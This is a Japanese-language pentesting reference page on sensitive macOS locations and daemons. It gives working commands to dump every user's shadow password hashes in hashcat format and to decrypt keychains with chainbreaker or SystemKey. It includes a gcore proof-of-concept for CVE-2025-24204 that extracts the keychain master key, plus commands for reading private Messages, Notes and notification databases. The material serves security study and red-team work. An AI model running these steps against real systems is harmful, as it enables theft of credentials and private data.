# <span class="translation-source-anchor" id="macos-sensitive-locations--interesting-daemons"></span>macOSの機密性の高い場所と注目すべきデーモン

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="passwords"></span>パスワード

### <span class="translation-source-anchor" id="shadow-passwords"></span>シャドウパスワード

シャドウパスワードは、ユーザーの設定とともに、**`/var/db/dslocal/nodes/Default/users/`** にあるplistファイルに保存されています。\
次のワンライナーを使うと、ハッシュ情報を含む**ユーザーに関するすべての情報**をダンプできます。

```bash
for l in /var/db/dslocal/nodes/Default/users/*; do if [ -r "$l" ];then echo "$l"; defaults read "$l"; fi; done
```

[**このようなスクリプト**](https://gist.github.com/teddziuba/3ff08bdda120d1f7822f3baf52e606c2)や[**こちらのスクリプト**](https://github.com/octomagon/davegrohl.git)を使うと、ハッシュを**hashcat**の**形式**に変換できます。

hashcat形式の`-m 7100`（macOS PBKDF2-SHA512）で、サービスアカウント以外のすべてのアカウントの認証情報をダンプする別のワンライナー：

```bash
sudo bash -c 'for i in $(find /var/db/dslocal/nodes/Default/users -type f -regex "[^_]*"); do plutil -extract name.0 raw $i | awk "{printf \$0\":\$ml\$\"}"; for j in {iterations,salt,entropy}; do l=$(k=$(plutil -extract ShadowHashData.0 raw $i) && base64 -d <<< $k | plutil -extract SALTED-SHA512-PBKDF2.$j raw -); if [[ $j == iterations ]]; then echo -n $l; else base64 -d <<< $l | xxd -p -c 0 | awk "{printf \"$\"\$0}"; fi; done; echo ""; done'
```

ユーザーの`ShadowHashData`を取得するもう1つの方法は、`dscl`を使うことです。`` sudo dscl . -read /Users/`whoami` ShadowHashData ``

#### <span class="translation-source-anchor" id="convert-copied-shadowhashdata-on-linux"></span>コピーしたShadowHashDataをLinuxで変換する

属性をLinuxのクラック用ホストにコピーした場合は、`ShadowHashData:`というラベルではなく、**16進数のバイト列だけ**を`shadowhash.hex`に保存します。Ubuntuでは、`libplist-utils`を使うと、macOSの`plutil`なしで、デコードしたバイナリplistを読みやすいXMLに変換できます。<sup>[[5]](#references)</sup>

```bash
sudo apt install libplist-utils
xxd -r -p shadowhash.hex > shadowhash.bplist
plistutil -i shadowhash.bplist -o shadowhash.xml -f xml1
```

XML内では、別個のSRP検証子ではなく、**`SALTED-SHA512-PBKDF2`** に含まれる`iterations`と、base64形式の`salt`および`entropy`を使用します。`salt_b64`と`entropy_b64`には、それぞれ対応するXMLの`<data>`内容を設定します。これらを16進数にデコードし、Hashcatのモード`7100`用に`$ml$<iterations>$<salt_hex>$<entropy_hex>`1行にまとめます。これは、特権を得てハッシュを入手した後に行うオフラインでの推測であり、初期アクセスや権限昇格の手法ではありません。<sup>[[5]](#references)[[6]](#references)</sup>

```bash
printf '%s' "$salt_b64" | base64 -d | xxd -p -c 2000
printf '%s' "$entropy_b64" | base64 -d | xxd -p -c 2000
```

### /etc/master.passwd

このファイルが**使用されるのは**、システムIDが**シングルユーザーモード**で実行されている場合に限られます（そのため、使用頻度は高くありません）。

### <span class="translation-source-anchor" id="keychain-dump"></span>キーチェーンのダンプ

securityバイナリを使って**復号済みのパスワードをダンプする**際には、ユーザーにこの操作を許可するよう求めるプロンプトが何度か表示されることに注意してください。

```bash
#security
security dump-trust-settings [-s] [-d] #List certificates
security list-keychains #List keychain dbs
security list-smartcards #List smartcards
security dump-keychain | grep -A 5 "keychain" | grep -v "version" #List keychains entries
security dump-keychain -d #Dump all the info, included secrets (the user will be asked for his password, even if root)
```

最近のmacOSで特に注目すべきバックエンドストアは、通常 **`~/Library/Keychains/login.keychain-db`** と **`/Library/Keychains/System.keychain`** です。これらはSQLiteを基盤とするファイルですが、平文へのアクセスは引き続き **`securityd`** を介して行われます。生のデータベースを盗んでも、ユーザーのパスワード、`SystemKey`、またはメモリ内のマスターキーも入手しない限り、主にメタデータと暗号化されたデータしか得られません。<sup>[[2]](#references)</sup>

### [Keychaindump](https://github.com/juuso/keychaindump)

> [!CAUTION]
> このコメント[juuso/keychaindump#10 (comment)](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760)によると、Big Surではこれらのツールはもう動作しないようです。

### <span class="translation-source-anchor" id="keychaindump-overview"></span>Keychaindumpの概要

**keychaindump**というツールは、macOSのキーチェーンからパスワードを抽出するために開発されましたが、[議論](https://github.com/juuso/keychaindump/issues/10#issuecomment-751218760)で示されているように、Big Surなどの新しいmacOSバージョンでは制約があります。**keychaindump**を使うには、攻撃者がアクセス権を取得し、**root**へ権限を昇格する必要があります。このツールは、利便性のためユーザーのログイン時にキーチェーンがデフォルトでロック解除され、アプリケーションがユーザーのパスワードを繰り返し入力しなくてもアクセスできるという仕組みを利用します。ただし、使用後に毎回キーチェーンをロックするよう設定している場合、**keychaindump**は効果を発揮しません。

**Keychaindump**は、Appleが認証および暗号処理を行うデーモンと説明している**securityd**という特定のプロセスを標的とします。このプロセスはキーチェーンへのアクセスに不可欠です。情報の抽出では、ユーザーのログインパスワードから派生した**マスターキー**を特定します。キーチェーンファイルを読み取るには、このキーが不可欠です。**マスターキー**を見つけるため、**keychaindump**は`vmmap`コマンドを使用して**securityd**のメモリヒープをスキャンし、`MALLOC_TINY`としてフラグ付けされた領域内で候補となるキーを探します。これらのメモリ位置を調べるには、次のコマンドを使用します。

```bash
sudo vmmap <securityd PID> | grep MALLOC_TINY
```

マスターキーの候補を特定した後、**keychaindump**はヒープ内を検索し、マスターキー候補を示す特定のパターン（`0x0000000000000018`）を探します。このキーを利用するには、難読化解除などの追加手順が必要です。手順の詳細は**keychaindump**のソースコードに記載されています。この分野を調査するアナリストは、キーチェーンの復号に必要な重要なデータが**securityd**プロセスのメモリ内に保存されていることに留意してください。**keychaindump**を実行するコマンドの例を以下に示します。

```bash
sudo ./keychaindump
```

### <span class="translation-source-anchor" id="chainbreaker"></span>チェーンブレーカー

[**Chainbreaker**](https://github.com/n0fate/chainbreaker)は、macOSのキーチェーンから、フォレンジック上適切な方法で次の種類の情報を抽出できます。

- ハッシュ化されたキーチェーンのパスワード。[hashcat](https://hashcat.net/hashcat/)または[John the Ripper](https://www.openwall.com/john/)での解析に使用できます
- インターネットパスワード
- 一般パスワード
- 秘密鍵
- 公開鍵
- X.509証明書
- セキュアノート
- AppleShareパスワード

キーチェーンのロック解除パスワード、[volafox](https://github.com/n0fate/volafox)または[volatility](https://github.com/volatilityfoundation/volatility)で取得したマスターキー、あるいはSystemKeyなどのロック解除ファイルがあれば、Chainbreakerはパスワードを平文でも出力します。

これらの方法でキーチェーンのロックを解除できない場合でも、Chainbreakerはその他の取得可能な情報をすべて表示します。

#### <span class="translation-source-anchor" id="dump-keychain-keys"></span>**キーチェーンキーをダンプ**

```bash
#Dump all keys of the keychain (without the passwords)
python2.7 chainbreaker.py --dump-all /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-systemkey"></span>**SystemKeyを使ってキーチェーンキーを（パスワードとともに）ダンプ**

```bash
# First, get the keychain decryption key
# To get this decryption key you need to be root and SIP must be disabled
hexdump -s 8 -n 24 -e '1/1 "%.2x"' /var/db/SystemKey && echo
## Use the previous key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-cracking-the-hash"></span>**ハッシュを解析してキーチェーンキーを（パスワードとともに）ダンプ**

```bash
# Get the keychain hash
python2.7 chainbreaker.py --dump-keychain-password-hash /Library/Keychains/System.keychain
# Crack it with hashcat
hashcat.exe -m 23100 --keep-guessing hashes.txt dictionary.txt
# Use the key to decrypt the passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-with-memory-dump"></span>**メモリダンプでキーチェーンの鍵（パスワードを含む）をダンプする**

[以下の手順](../index.html#dumping-memory-with-osxpmem)に従って**メモリダンプ**を実行します

```bash
#Use volafox (https://github.com/n0fate/volafox) to extract possible keychain passwords
# Unfortunately, Volafox does not support recent macOS versions
python vol.py -i ~/Desktop/show/macosxml.mem -o keychaindump

#Try to extract the passwords using the extracted keychain passwords
python2.7 chainbreaker.py --dump-all --key 0293847570022761234562947e0bcd5bc04d196ad2345697 /Library/Keychains/System.keychain
```

#### <span class="translation-source-anchor" id="dump-keychain-keys-with-passwords-using-users-password"></span>**ユーザーのパスワードを使ってキーチェーンの鍵（パスワードを含む）をダンプする**

ユーザーのパスワードが分かっていれば、それを使って**ユーザーに属するキーチェーンをダンプして復号**できます。

```bash
#Prompt to ask for the password
python2.7 chainbreaker.py --dump-all --password-prompt /Users/<username>/Library/Keychains/login.keychain-db
```

### <span class="translation-source-anchor" id="keychain-master-key-via-gcore-entitlement-cve-2025-24204"></span>`gcore`のエンタイトルメントを介したキーチェーンのマスターキー（CVE-2025-24204）

macOS 15.0（Sequoia）には、**`com.apple.system-task-ports.read`** エンタイトルメントを持つ`/usr/bin/gcore`が搭載されていたため、ローカル管理者（または悪意のある署名済みアプリ）が、SIP/TCCが有効でも**あらゆるプロセスのメモリをダンプ**できました。`securityd`をダンプすると、**キーチェーンのマスターキー**が平文で漏えいし、ユーザーのパスワードなしで`login.keychain-db`を復号できます。<sup>[[1]](#references)</sup>

**脆弱なビルド（15.0～15.2）での簡単な再現手順：**

```bash
sudo pgrep securityd        # usually a single PID
sudo gcore -o /tmp/securityd $(pgrep securityd)   # produces /tmp/securityd.<pid>
python3 - <<'PY'
import mmap,re,sys
with open('/tmp/securityd.'+sys.argv[1],'rb') as f:
    mm=mmap.mmap(f.fileno(),0,access=mmap.ACCESS_READ)
    for m in re.finditer(b'\x00\x00\x00\x00\x00\x00\x00\x18.{96}',mm):
        c=m.group(0)
        if b'SALTED-SHA512-PBKDF2' in c: print(c.hex()); break
PY $(pgrep securityd)
```
抽出した16進数のキーをChainbreaker（`--key <hex>`）に渡して、ログインキーチェーンを復号します。Appleは**macOS 15.3以降**でこのエンタイトルメントを削除したため、これは未修正のSequoiaビルド、または脆弱なバイナリが残っているシステムでのみ機能します。

### kcpassword

**kcpassword**ファイルには**ユーザーのログインパスワード**が保存されていますが、システム所有者が**自動ログインを有効にしている**場合に限られます。そのため、パスワードを尋ねられることなくユーザーが自動的にログインします（あまり安全ではありません）。

パスワードはファイル **`/etc/kcpassword`** 内に、キー **`0x7D 0x89 0x52 0x23 0xD2 0xBC 0xDD 0xEA 0xA3 0xB9 0x1F`** とのXOR形式で保存されています。ユーザーのパスワードがキーより長い場合、キーは繰り返し使われます。\
そのため、[**このスクリプト**](https://gist.github.com/opshope/32f65875d45215c3677d)などを使えば、パスワードを簡単に復元できます。

## <span class="translation-source-anchor" id="interesting-information-in-databases"></span>データベース内の注目すべき情報

### <span class="translation-source-anchor" id="messages"></span>メッセージ

```bash
sqlite3 $HOME/Library/Messages/chat.db .tables
sqlite3 $HOME/Library/Messages/chat.db 'select * from message'
sqlite3 $HOME/Library/Messages/chat.db 'select * from attachment'
sqlite3 $HOME/Library/Messages/chat.db 'select * from deleted_messages'
sqlite3 $HOME/Suggestions/snippets.db 'select * from emailSnippets'
```

### <span class="translation-source-anchor" id="notifications"></span>通知

**Sequoia**以前では、通常、通知センターのストアは **`$(getconf DARWIN_USER_DIR)/com.apple.notificationcenter/db2/db`** にあります。**Sequoia以降**では、AppleはこれをTCCで保護されたグループコンテナ **`$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db`** に移しました。

注目すべき情報のほとんどは**blob**列に保存されているため、その内容を抽出し、人が読める形式に変換する必要があります（`plutil -p -`、`strings`、または簡単なパーサーを使用）。簡単なトリアージの例：

```bash
# Legacy location (older releases / affected builds)
DA=$(getconf DARWIN_USER_DIR)
strings "$DA/com.apple.notificationcenter/db2/db" | grep -i -A4 slack
sqlite3 "$DA/com.apple.notificationcenter/db2/db"   "select hex(data) from record order by delivered_date desc limit 1;" | xxd -r -p - | plutil -p -

# Sequoia+ location (TCC-protected)
sqlite3 "$HOME/Library/Group Containers/group.com.apple.usernoted/db2/db"   "select app_identifier, presented, datetime(delivered_date+978307200,'unixepoch'), hex(data) from record order by delivered_date desc limit 5;"
```

#### <span class="translation-source-anchor" id="recent-privacy-issues-notificationcenter-db"></span>最近のプライバシー問題（NotificationCenter DB）

- macOS **14.7～15.1**では、Appleは適切な秘匿化を行わずに通知バナーの内容をSQLiteの`db2/db`に保存していました。CVE **CVE-2024-44292/44293/40838/54504**により、ローカルユーザーはDBを開くだけで（TCCの確認なしに）他のユーザーの通知テキストを読めました。<sup>[[3]](#references)</sup>
- Appleは、新しいSequoiaビルドでDBを`group.com.apple.usernoted`に移し、TCCで保護することで対策しました。そのため、現行システムで読み取るには通常、適切なユーザーコンテキストかTCCの回避が必要です。<sup>[[4]](#references)</sup>
- 古いエンドポイントでは、アーティファクトを保持したい場合、更新や再起動の前に`db`、`db-wal`、`db-shm`の各ファイルをまとめてコピーしてください。

### <span class="translation-source-anchor" id="notes"></span>説明

ユーザーの**メモ**は`~/Library/Group Containers/group.com.apple.notes/NoteStore.sqlite`にあります

```bash
sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite .tables

# ZICNOTEDATA.ZDATA is usually a gzip-compressed protobuf blob
for i in $(sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select Z_PK from ZICNOTEDATA;"); do sqlite3 ~/Library/Group\ Containers/group.com.apple.notes/NoteStore.sqlite "select writefile('body1.gz.z', ZDATA) from ZICNOTEDATA where Z_PK = '$i';"; zcat body1.gz.z ; done
```

上記のワンライナーで出力が多すぎる場合は、`ZICNOTEDATA.ZDATA`をエクスポートしてgunzipで展開し、protobufを解析してください。通常、SQLiteに対して`strings`を直接実行するよりも信頼性が高い方法です。

### <span class="translation-source-anchor" id="background-tasks--login-items"></span>バックグラウンドタスク／ログイン項目

**Ventura**以降、ユーザーが承認したログイン項目といくつかのバックグラウンドタスクは、**BTM**ストア（**`~/Library/Application Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm`** など）と バージョン付きのシステムキャッシュ **`/private/var/db/com.apple.backgroundtaskmanagement/BackgroundItems-v<xx>.btm`** で追跡されています。

これらのファイルは、永続化の仕組み、ヘルパーツール、一部のMDM管理下のバックグラウンド項目をすばやく特定するのに役立ちます。

```bash
plutil -p ~/Library/Application\ Support/com.apple.backgroundtaskmanagementagent/backgrounditems.btm | head -100
sfltool dumpbtm
```

永続化の観点やBTMの内部構造については、[自動起動場所のページ](../../macos-auto-start-locations.md#login-items)と[バックグラウンドタスク管理のノート](../macos-security-protections/README.md#background-tasks-management)を参照してください。

## <span class="translation-source-anchor" id="preferences"></span>環境設定

macOSアプリでは環境設定は **`$HOME/Library/Preferences`** にあり、iOSでは`/var/mobile/Containers/Data/Application/<UUID>/Library/Preferences`にあります。

macOSでは、CLIツールの **`defaults`** を使って**環境設定ファイルを変更**できます。

**`/usr/sbin/cfprefsd`** は、XPCサービス`com.apple.cfprefsd.daemon`および`com.apple.cfprefsd.agent`を提供しており、環境設定の変更などの操作を実行するために呼び出すことができます。

## <span class="translation-source-anchor" id="opendirectory-permissionsplist"></span>OpenDirectory のアクセス権.plist

ファイル`/System/Library/OpenDirectory/permissions.plist`には、ノード属性に適用される権限が含まれており、SIPによって保護されています。\
このファイルは、特定のユーザーにUUID（uidではなく）で権限を付与し、`ShadowHashData`、`HeimdalSRPKey`、`KerberosKeys`などの特定の機密情報へのアクセスを可能にします。

```xml
[...]
<key>dsRecTypeStandard:Computers</key>
<dict>
	<key>dsAttrTypeNative:ShadowHashData</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
	<key>dsAttrTypeNative:KerberosKeys</key>
	<array>
		<dict>
			<!-- allow wheel even though it's implicit -->
			<key>uuid</key>
			<string>ABCDEFAB-CDEF-ABCD-EFAB-CDEF00000000</string>
			<key>permissions</key>
			<array>
				<string>readattr</string>
				<string>writeattr</string>
			</array>
		</dict>
	</array>
[...]
```

## <span class="translation-source-anchor" id="system-notifications"></span>システム通知

### <span class="translation-source-anchor" id="darwin-notifications"></span>Darwin通知

通知を管理する主なデーモンは **`/usr/sbin/notifyd`** です。通知を受信するには、クライアントは`com.apple.system.notification_center` Machポートを介して登録する必要があります（`sudo lsmp -p <pid notifyd>`で確認できます）。デーモンは`/etc/notify.conf`ファイルで設定できます。

通知に使われる名前は一意の逆引きDNS形式であり、そのいずれかに通知が送信されると、処理可能であることを示したクライアントが受信します。

notifydプロセスにシグナルSIGUSR2を送信し、生成されたファイルを読み取ることで、現在の状態をダンプして（すべての名前を確認して）できます。`/var/run/notifyd_<pid>.status`:

```bash
ps -ef | grep -i notifyd
    0   376     1   0 15Mar24 ??        27:40.97 /usr/sbin/notifyd

sudo kill -USR2 376

cat /var/run/notifyd_376.status
[...]
pid: 94379   memory 5   plain 0   port 0   file 0   signal 0   event 0   common 10
  memory: com.apple.system.timezone
  common: com.apple.analyticsd.running
  common: com.apple.CFPreferences._domainsChangedExternally
  common: com.apple.security.octagon.joined-with-bottle
[...]
```

### <span class="translation-source-anchor" id="distributed-notification-center"></span>分散通知センター

メインバイナリが **`/usr/sbin/distnoted`** である**分散通知センター**も、通知を送信する方法の一つです。いくつかのXPCサービスを公開し、クライアントの検証を試みるチェックを実行します。

### <span class="translation-source-anchor" id="apple-push-notifications-apn"></span>Appleプッシュ通知（APN）

この場合、アプリケーションは**トピック**に登録できます。クライアントは **`apsd`** を介してAppleのサーバーに接続し、トークンを生成します。\
その後、プロバイダもトークンを生成し、Appleのサーバーに接続してクライアントにメッセージを送信できるようになります。これらのメッセージはローカルで **`apsd`** によって受信され、通知を待機しているアプリケーションに中継されます。

環境設定は`/Library/Preferences/com.apple.apsd.plist`にあります。

メッセージを保存するローカルデータベースは、macOSでは`/Library/Application\ Support/ApplePushService/aps.db`、iOSでは`/var/mobile/Library/ApplePushService`にあります。テーブルは`incoming_messages`、`outgoing_messages`、`channel`の3つです。

```bash
sudo sqlite3 /Library/Application\ Support/ApplePushService/aps.db
```

次のコマンドを使って、デーモンと接続に関する情報を取得することもできます。

```bash
/System/Library/PrivateFrameworks/ApplePushService.framework/apsctl status
```

## <span class="translation-source-anchor" id="user-notifications"></span>ユーザー通知

これらは、ユーザーが画面上で確認する通知です。

- **`CFUserNotification`**：このAPIを使うと、メッセージを含むポップアップを画面に表示できます。
- **Bulletin Board**：iOSでバナーを表示します。バナーは消えた後、通知センターに保存されます。
- **`NSUserNotificationCenter`**：macOSの従来の通知センターサービスです。古いバージョンでは、データベースは通常`/var/folders/<user temp>/0/com.apple.notificationcenter/db2/db`にあります。Sequoia以降では、`~/Library/Group Containers/group.com.apple.usernoted/db2/db`に移動しました。

## <span class="translation-source-anchor" id="references"></span>参考資料

- [1] [HelpNetSecurity – macOSのgcoreエンタイトルメントによるKeychainマスターキーの抽出（CVE-2025-24204）](https://www.helpnetsecurity.com/2025/09/04/macos-gcore-vulnerability-cve-2025-24204/)
- [2] [Appleプラットフォームセキュリティ – Keychainデータ保護](https://support.apple.com/guide/security/keychain-data-protection-secb0694df1a/web)
- [3] [Rapid7 – 通知センターのSQLite情報漏えい（CVE-2024-44292ほか）](https://www.rapid7.com/db/vulnerabilities/apple-osx-notificationcenter-cve-2024-44292/)
- [4] [9to5Mac – macOS Sequoiaの通知センターデータベースをめぐるプライバシー懸念にAppleが対応](https://9to5mac.com/2024/09/01/security-bite-apple-addresses-privacy-concerns-around-notification-center-database-in-macos-sequoia/)
- [5] [SRA Labs – macOSのパスワード解読](https://labs.sra.io/posts/macospasswordcracking)
- [6] [Hashcatのハッシュ例 – macOS v10.8以降（PBKDF2-SHA512）](https://hashcat.net/wiki/doku.php?id=example_hashes)

{{#include ../../../banners/hacktricks-training.md}}
